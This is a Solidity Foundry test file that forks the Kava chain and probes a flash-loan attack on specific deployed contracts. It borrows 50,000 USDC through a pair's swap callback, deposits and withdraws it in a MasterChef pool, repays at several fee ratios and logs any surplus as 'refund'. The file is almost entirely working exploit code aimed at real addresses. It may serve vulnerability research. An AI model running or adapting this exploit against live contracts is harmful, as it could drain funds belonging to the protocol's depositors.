// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function warp(uint256) external; function envOr(string calldata,string calldata) external returns(string memory); }
interface IERC20 { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); }
interface IMasterChef { function deposit(uint256,uint256) external; function withdraw(uint256,uint256) external; }
interface IPair { function swap(uint256,uint256,address,bytes calldata) external; }
contract KavaFeeProbe {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant CHEF=0xAbF3edbDf79dAfBBd9AaDBe2efEC078E557762D7;
    address constant USDC=0xfA9343C3897324496A05fC75abeD6bAC29f8A40f;
    address constant PAIR=0xB65D7381686A7829dC238AbF785BB2dEE313fB20;
    uint256 constant PIN=24177607;
    uint256 public ratio; uint256 public refund; bool public ok;
    event log_named_uint(string key, uint256 val);
    event log_named_string(string key, string val);
    function setUp() public { vm.createSelectFork(vm.envOr("KAVA_RPC","https://evm.kava-rpc.com"), PIN); }
    function run(uint256 r) internal {
        ratio=r;
        IMasterChef(CHEF).deposit(30,0);
        vm.warp(block.timestamp+31 days);
        uint256 X=50_000e6;
        try IPair(PAIR).swap(0,X,address(this),abi.encode(X)) {
            emit log_named_uint("SUCCESS_ratio",r);
            emit log_named_uint("refund",refund);
        } catch (bytes memory) {
            emit log_named_uint("FAIL_ratio",r);
        }
    }
    function hook(address,uint256,uint256 amount1,bytes calldata data) external {
        require(msg.sender==PAIR,"sender");
        uint256 X=abi.decode(data,(uint256));
        IERC20(USDC).approve(CHEF,type(uint256).max);
        IMasterChef(CHEF).deposit(30,X);
        IMasterChef(CHEF).withdraw(30,X);
        uint256 bal=IERC20(USDC).balanceOf(address(this));
        uint256 repay=X+(X*ratio)/10000+1;
        IERC20(USDC).transfer(PAIR,repay);
        refund=bal-repay;
    }
    function testR0() public { run(0); }
    function testR1() public { run(1); }
    function testR2() public { run(2); }
    function testR3() public { run(3); }
    function testR4() public { run(4); }
    function testR5() public { run(5); }
    function testR10() public { run(10); }
    function testR20() public { run(20); }
    function testR30() public { run(30); }
}
